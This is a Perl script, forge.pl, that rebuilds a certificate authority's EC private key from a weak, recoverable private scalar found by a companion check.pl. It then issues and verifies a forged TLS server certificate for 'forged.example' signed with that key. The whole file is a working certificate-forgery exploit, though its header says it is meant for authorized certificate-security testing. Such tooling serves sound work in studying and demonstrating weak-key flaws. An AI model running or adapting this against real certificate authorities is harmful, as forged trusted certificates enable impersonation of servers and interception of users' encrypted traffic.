#!/usr/bin/env perl
#
# forge.pl reconstructs a vulnerable EC CA key and issues a test leaf certificate
#
# USAGE
#   perl forge.pl <cert_or_chain.pem> [N]
#
# ARGS
#   cert_or_chain.pem   PEM certificate or concatenated certificate chain
#   N                   1-based certificate index (default: 2)
#
# E.g.,
#   perl forge.pl chain.pem
#   perl forge.pl chain.pem 1
#   perl forge.pl chain.pem 3
#
# REQs
#   - Perl 5.10+ with Math::BigInt, MIME::Base64 and File::Temp
#   - OpenSSL available in PATH
#   - check.pl in the same directory as this script
#   - Optional Color.pm for coloured terminal output
#
# BEHAVIOR
#   1. Extracts certificate N from the supplied PEM file
#   2. Runs check.pl to recover a vulnerable EC private scalar
#   3. Reconstructs the corresponding SEC1 EC private key
#   4. Confirms the reconstructed key matches the certificate
#   5. Generates a new EC private key and CSR for forged.example
#   6. Signs the CSR with the reconstructed CA private key
#   7. Verifies the result, anchored at the input's self-signed root(s)
#      (-partial_chain on the selected CA if the input has none)
#
# OUTPUT
#   Artifacts are retained in a temporary directory:
#     ca.pem           Selected CA certificate
#     ca.key           Reconstructed CA private key (sensitive)
#     leaf.key         Generated leaf private key (sensitive)
#     leaf.csr         Leaf certificate signing request
#     leaf.ext         X.509v3 certificate extensions
#     forged_leaf.pem  Signed leaf certificate
#     roots.pem        Self-signed input certs (trust anchors), if any
#     untrusted.pem    Non-self-signed input certs, selected CA included
#
# NOTES
#   - Certificate chains are assumed to be leaf-first
#   - Supports P-256 and P-384
#   - A recovered private key does not imply that every certificate
#     chain, TLS client, or trust store will accept the forged leaf
#   - OpenSSL verification applies to the local trust configuration
#   - No self-signed root in the input: verify anchors at the selected
#     CA itself (-partial_chain), a weaker but sufficient demo
#   - Private keys are retained for inspection; handle them securely
#   - Intended for authorized certificate-security testing only
#

use strict;
use warnings;

use MIME::Base64 qw(encode_base64);
use Math::BigInt;
use File::Temp qw(tempdir);
use FindBin;
use lib $FindBin::Bin;

BEGIN {
    unless (eval { require Color; Color->import; 1 }) {
        no warnings 'once';
        *paint = sub { $_[1] };
    }
}

# Args

my ($file, $which) = @ARGV;

die "usage: $0 cert_or_chain.pem [N]\n"
    unless defined $file && -f $file && @ARGV <= 2;

$which //= 2;

die "certificate index must be a positive integer\n"
    unless $which =~ /^[1-9][0-9]*$/;


# Curve definitions

my %curve = (
    'P-384' => {
        len   => 48,
        md    => 'sha384',
        oid   => "\x2b\x81\x04\x00\x22",
        ec    => 'secp384r1',
        order => '0xffffffffffffffffffffffffffffffffffffffffffffffff'
               . 'c7634d81f4372ddf581a0db248b0a77aecec196accc52973',
    },
    'P-256' => {
        len   => 32,
        md    => 'sha256',
        oid   => "\x2a\x86\x48\xce\x3d\x03\x01\x07",
        ec    => 'prime256v1',
        order => '0xffffffff00000000ffffffffffffffff'
               . 'bce6faada7179e84f3b9cac2fc632551',
    },
);


# ASN.1 DER helpers

sub der_len {
    my $n = shift;

    return pack('C', $n) if $n < 0x80;

    my $b = '';

    while ($n) {
        $b = pack('C', $n & 0xff) . $b;
        $n >>= 8;
    }

    return pack('C', 0x80 | length($b)) . $b;
}

sub tlv {
    my ($tag, $value) = @_;

    return pack('C', $tag)
         . der_len(length($value))
         . $value;
}

# SEC1 ECPrivateKey (RFC 5915)

sub key_pem {
    my ($scalar, $cv) = @_;

    die "invalid private scalar\n"
        unless defined $scalar && $scalar =~ /^[0-9]+$/;

    my $n = Math::BigInt->new($scalar);
    my $order = Math::BigInt->from_hex($cv->{order});

    die "malformed order constant for '$cv->{ec}'\n"
        if length($cv->{order}) != 2 + 2 * $cv->{len};

    die "private scalar outside curve range\n"
        if $n->is_zero() || $n->is_neg() || $n->bcmp($order) >= 0;

    my $hex = $n->as_hex();
    $hex =~ s/^0x//;

    my $width = 2 * $cv->{len};

    die "private scalar exceeds coordinate width\n"
        if length($hex) > $width;

    $hex = ('0' x ($width - length($hex))) . $hex;

    my $raw = pack('H*', $hex);

    my $der = tlv(
        0x30,
          tlv(0x02, "\x01")
        . tlv(0x04, $raw)
        . tlv(0xa0, tlv(0x06, $cv->{oid}))
    );

    my $b64 = encode_base64($der, '');

    $b64 =~ s/(.{1,64})/$1\n/g;

    return "-----BEGIN EC PRIVATE KEY-----\n"
         . $b64
         . "-----END EC PRIVATE KEY-----\n";
}


# File and process helpers

sub write_file {
    my ($path, $data, $private) = @_;

    open my $fh, '>', $path
        or die "cannot open $path: $!\n";

    binmode($fh)
        or die "cannot set binary mode on $path: $!\n";

    if ($private) {
        chmod 0600, $path
            or die "cannot restrict permissions on $path: $!\n";
    }

    print {$fh} $data
        or die "cannot write $path: $!\n";

    close $fh
        or die "cannot close $path: $!\n";
}

sub slurp {
    my ($path) = @_;

    open my $fh, '<', $path
        or die "cannot open $path: $!\n";

    binmode($fh)
        or die "cannot set binary mode on $path: $!\n";

    local $/;
    my $data = <$fh>;

    die "cannot read $path: $!\n"
        if !defined($data) && !$fh->eof;

    close $fh
        or die "cannot close $path: $!\n";

    return $data // '';
}

sub run {
    my @cmd = @_;

    system(@cmd);

    die "cannot execute $cmd[0]: $!\n"
        if $? == -1;

    die "$cmd[0] terminated by signal " . ($? & 127) . "\n"
        if $? & 127;

    my $exit = $? >> 8;

    die "$cmd[0] exited with status $exit\n"
        if $exit != 0;

    return 1;
}

# Capture stdout without a shell; returns (output, exit status).

sub capture {
    my @cmd = @_;

    open my $fh, '-|', @cmd
        or die "cannot execute $cmd[0]: $!\n";

    local $/;
    my $output = <$fh>;

    close $fh;
    my $status = $?;

    die "$cmd[0] failed to execute: $!\n"
        if $status == -1;

    die "$cmd[0] terminated by signal " . ($status & 127) . "\n"
        if $status & 127;

    return ($output // '', $status >> 8);
}

sub cert_cn {
    my ($path) = @_;

    my ($output, $status) = capture(
        'openssl', 'x509',
        '-in', $path,
        '-noout', '-subject',
        '-nameopt', 'multiline',
    );

    return '?' if $status != 0;

    my ($cn) = $output =~ /^\s*commonName\s*=\s*(.+?)\s*$/m;

    return $cn // '?';
}

# Self-signed iff issuer DN equals subject DN (RFC2253 text form)

sub is_self_signed {
    my ($pem, $probe_path) = @_;

    write_file($probe_path, "$pem\n");

    my ($out, $status) = capture(
        'openssl', 'x509',
        '-in',      $probe_path,
        '-noout',   '-subject', '-issuer',
        '-nameopt', 'RFC2253',
    );

    return 0 if $status != 0;

    my ($subject) = $out =~ /^subject=(.*)$/m;
    my ($issuer)  = $out =~ /^issuer=(.*)$/m;

    return defined $subject && defined $issuer && $subject eq $issuer;
}


# Extract selected certificate
my $certs = slurp($file);

my @all = $certs =~
    /(-----BEGIN CERTIFICATE-----.*?-----END CERTIFICATE-----)/gs;

die "no certificates in $file\n"
    unless @all;

die "$file has only " . scalar(@all) . " certificate(s)\n"
    if $which > @all;

my $selected = $which - 1;
my $ca_pem = $all[$selected];

my $dir = tempdir(CLEANUP => 0);

write_file("$dir/ca.pem", "$ca_pem\n");

# Recover private scalar
my ($out, $check_status) = capture(
    $^X,
    "$FindBin::Bin/check.pl",
    "$dir/ca.pem",
);

$out =~ s/\e\[[0-9;]*m//g;    # strip ANSI SGR before matching

unless (
    $out =~ /\b(P-\d+)\s+COMPROMISED\s+private scalar = (\d+)/
) {
    my $subj = cert_cn("$dir/ca.pem");

    die "cert [$which] ($subj) has no recoverable small scalar"
      . " (check.pl exit status $check_status)\n";
}

my ($cname, $scalar) = ($1, $2);

die "unsupported curve: $cname\n"
    unless exists $curve{$cname};

die "check.pl exited with status $check_status despite reporting a scalar\n"
    if $check_status != 0;

my $cv = $curve{$cname};
my $ca_cn = cert_cn("$dir/ca.pem");

print "forging a leaf under ",
    paint('cyan', $ca_cn),
    " ($cname, scalar $scalar)\n";


# Reconstruct CA private key and validate public key
write_file(
    "$dir/ca.key",
    key_pem($scalar, $cv),
    1,
);

my ($pub_from_key, $key_status) = capture(
    'openssl', 'pkey',
    '-in', "$dir/ca.key",
    '-pubout',
);

die "could not extract reconstructed public key\n"
    if $key_status != 0;

my ($pub_from_cert, $cert_status) = capture(
    'openssl', 'x509',
    '-in', "$dir/ca.pem",
    '-noout',
    '-pubkey',
);

die "could not extract certificate public key\n"
    if $cert_status != 0;

die "rebuilt key does not match the certificate's public key\n"
    unless $pub_from_key eq $pub_from_cert;


# Generate test leaf private key and CSR
my $host = 'forged.example';

run(
    'openssl', 'genpkey',
    '-algorithm', 'EC',
    '-pkeyopt', "ec_paramgen_curve:$cv->{ec}",
    '-out', "$dir/leaf.key",
);

chmod 0600, "$dir/leaf.key"
    or die "cannot restrict leaf key permissions: $!\n";

run(
    'openssl', 'req',
    '-new',
    '-key', "$dir/leaf.key",
    '-subj', "/CN=$host",
    '-out', "$dir/leaf.csr",
);

# Explicit TLS server certificate extensions
write_file(
    "$dir/leaf.ext",
    "[leaf_ext]\n"
    . "basicConstraints=critical,CA:FALSE\n"
    . "keyUsage=critical,digitalSignature\n"
    . "extendedKeyUsage=serverAuth\n"
    . "subjectAltName=DNS:$host\n"
);


# Sign leaf using reconstructed CA private key
run(
    'openssl', 'x509', '-req',
    '-in', "$dir/leaf.csr",
    '-CA', "$dir/ca.pem",
    '-CAkey', "$dir/ca.key",
    '-set_serial', '0x' . do {
        my ($serial, $status) = capture(
            'openssl', 'rand', '-hex', '16'
        );
        die "could not generate serial number\n" if $status != 0;
        chomp $serial;
        $serial;
    },
    '-days', '365',
    "-$cv->{md}",
    '-extfile', "$dir/leaf.ext",
    '-extensions', 'leaf_ext',
    '-out', "$dir/forged_leaf.pem",
);


# Self-signed input certs go to -CAfile, fall back to partial_chain anchored at the selected CA

my $probe = tempdir(CLEANUP => 1);

my (@root_idx, @int_idx);
for my $i (0 .. $#all) {
    if (is_self_signed($all[$i], "$probe/cert.pem")) {
        push @root_idx, $i;
    }
    else {
        push @int_idx, $i;
    }
}

my $have_root = @root_idx ? 1 : 0;

if ($have_root) {
    write_file(
        "$dir/roots.pem",
        join('', map { "$all[$_]\n" } @root_idx),
    );
}

if (@int_idx) {
    write_file(
        "$dir/untrusted.pem",
        join('', map { "$all[$_]\n" } @int_idx),
    );
}

# Verify chain and TLS server identity
print "\n";
print "  forged: ",
    paint('cyan', "CN=$host"),
    " signed by $ca_cn\n";

my @verify = (
    'openssl', 'verify',
    '-show_chain',
    '-purpose', 'sslserver',
    '-verify_hostname', $host,
);

if ($have_root) {
    push @verify, '-CAfile', "$dir/roots.pem";
    print "  anchor: self-signed root(s) from the input chain\n";
}
else {
    push @verify, '-partial_chain', '-CAfile', "$dir/ca.pem";
    print "  anchor: ",
        paint('cyan', $ca_cn),
        " itself (-partial_chain: no self-signed root in input)\n";
}

# Selected CA stays in the untrusted pool: the verifier finds it by chain building
push @verify, ('-untrusted', "$dir/untrusted.pem")
    if @int_idx;

push @verify, "$dir/forged_leaf.pem";

# Inherit output so openssl's diagnostics show; check the real exit status
my $verify_ok = eval {
    run(@verify);
    1;
};

if ($verify_ok) {
    print "  verify: ",
        paint('bold green', 'OK'),
        "  (local OpenSSL TLS-server verification passed)\n";
} else {
    print "  verify: ",
        paint('bold red', 'FAILED'),
        "\n";

    print "  reason: $@";
    print "  artifacts: ", paint('cyan', $dir), "\n";

    exit 1;
}

print "\nforged leaf and rebuilt CA key kept in: ",
    paint('cyan', $dir), "\n";

exit 0;
